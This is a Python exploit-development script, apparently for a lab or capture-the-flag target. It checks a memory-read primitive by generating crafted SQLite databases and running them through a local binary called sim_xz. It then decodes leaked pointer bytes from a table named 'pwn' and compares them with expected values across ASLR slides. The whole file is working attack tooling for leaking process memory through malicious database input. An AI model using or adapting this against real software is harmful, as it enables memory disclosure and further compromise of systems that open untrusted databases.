#!/usr/bin/env python3
import os, sqlite3, struct, subprocess, sys
BASE=0x5353a0; P0=0x1E41548F8; D=2147483393; W='/tmp/dyn-read'
def enc(v):
    out=[]
    while True:
        out.append(v&0x7f); v>>=7
        if v==0: break
    out.reverse(); return bytes([x|0x80 for x in out[:-1]]+[out[-1]])
def run(slide, k):
    P=P0+slide; buf=bytearray(64); buf[0:8]=struct.pack('<Q',P)
    buf[0x18:0x20]=struct.pack('<Q',0x7F1234567800); buf[0x20:0x28]=struct.pack('<Q',0x7F1234573C00)
    open(W+'/ptr.bin','wb').write(buf)
    subprocess.run(['python3',W+'/gen_read.py',W+'/base_2048.db',W+'/at.db',str(k),'--static',hex(BASE)],
                   env=dict(os.environ,QMODE='offset'),check=True,capture_output=True,cwd=W)
    try: os.remove(W+'/at_out.db')
    except FileNotFoundError: pass
    p=subprocess.run([W+'/sim_xz','run',W+'/at.db',W+'/at_out.db'],env=dict(os.environ,XZ_FAKE_FILE=W+'/ptr.bin'),
                     capture_output=True,cwd=W,timeout=60)
    if p.returncode!=0: return None, p.returncode
    con=sqlite3.connect(W+'/at_out.db'); con.execute('PRAGMA writable_schema=ON')
    for (v,) in con.execute('select * from pwn'):
        if str(v).startswith('row:'): return (int(str(v)[4:])-D)&0xFFFFFFFFFFFFFFFF, 0
    return None, -1
for a in sys.argv[1:]:
    slide=int(a,0); P=P0+slide; b=P.to_bytes(8,'little')
    res=[]
    for k in range(5):
        g, rc = run(slide, k)
        if g is None: res.append("%d:none(rc=%d)"%(k,rc)); continue
        # value-based check: decode g as varint value; expected varint VALUE at b[k:]
        v=0; n=0
        while True:
            v=(v<<7)|(b[k+n]&0x7f); n+=1
            if b[k+n-1]<0x80 or n>7: break
        res.append("%d:%s" % (k, ("ok" if g==v else "GARB(%X exp %X)"%(g,v))))
    print("slide=0x%08X b=%s  %s" % (slide, b.hex(), " ".join(res)), flush=True)
